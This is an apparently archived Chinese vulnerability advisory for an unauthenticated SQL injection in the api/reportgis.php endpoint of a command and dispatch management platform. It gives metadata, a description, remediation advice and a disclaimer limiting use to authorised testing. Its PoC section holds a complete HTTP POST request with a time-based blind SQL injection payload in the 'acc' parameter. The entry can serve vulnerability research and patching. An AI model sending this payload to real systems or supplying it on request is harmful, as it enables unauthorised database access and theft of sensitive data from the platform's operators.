---
title: 指挥调度管理平台api/reportgis.php存在未授权SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 指挥调度管理平台
published: '2026-02-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-10777.html
biupoc_url: https://poc.biu.life/ti/-8pnQj93Lh4V6d6_CeafUj0BWDUUwhEVLv7TJ14QBr3by9SnldQB0Gc86i3hDa4wSjPy1-DB9eGvrlRtEzCzlnOEwIMHi-Q7k69MPnLUw0oAW6-4BxBQsw2MtbV3ZOlUV5o
references:
- https://www.ddpoc.com/DVB-2026-10777.html
- https://ddpoc.com/DVB-2025-9083.html
- https://www.ddpoc.com/DVB-2026-11021.html
---

# 指挥调度管理平台api/reportgis.php存在未授权SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-8pnQj93Lh4V6d6_CeafUj0BWDUUwhEVLv7TJ14QBr3by9SnldQB0Gc86i3hDa4wSjPy1-DB9eGvrlRtEzCzlnOEwIMHi-Q7k69MPnLUw0oAW6-4BxBQsw2MtbV3ZOlUV5o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：指挥调度管理平台
- **收录日期**：2026-02-04
- **PoC 状态**：Public

## 描述

指挥调度管理平台的 api/reportgis.php文件存在 SQL 注入漏洞，攻击者可通过构造恶意请求参数（如 GET/POST 数据）注入非法 SQL代码，从而绕过身份验证、窃取数据库敏感信息或执行任意数据库操作。该漏洞源于代码层未对用户输入进行严格的参数化过滤或预编译处理，存在较高的安全风险。建议修复措施包括：使用参数化查询（PreparedStatements）、对输入数据进行白名单校验、升级至安全版本，并部署 WAF 进行防护。

## PoC

```http
POST /api/client/reportgis.php HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 58
User-Agent: Moziilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.212 Safari/537.36

acc=1' AND (SELECT 4068 FROM (SELECT(SLEEP(4)))Vgsc)-- QHH
```

独立文件：[`pocs/2026/2026_指挥调度管理平台api-reportgis-php存在未授权sql注入漏洞.http`](../../pocs/2026/2026_指挥调度管理平台api-reportgis-php存在未授权sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2026-10777.html
- https://ddpoc.com/DVB-2025-9083.html
- https://www.ddpoc.com/DVB-2026-11021.html
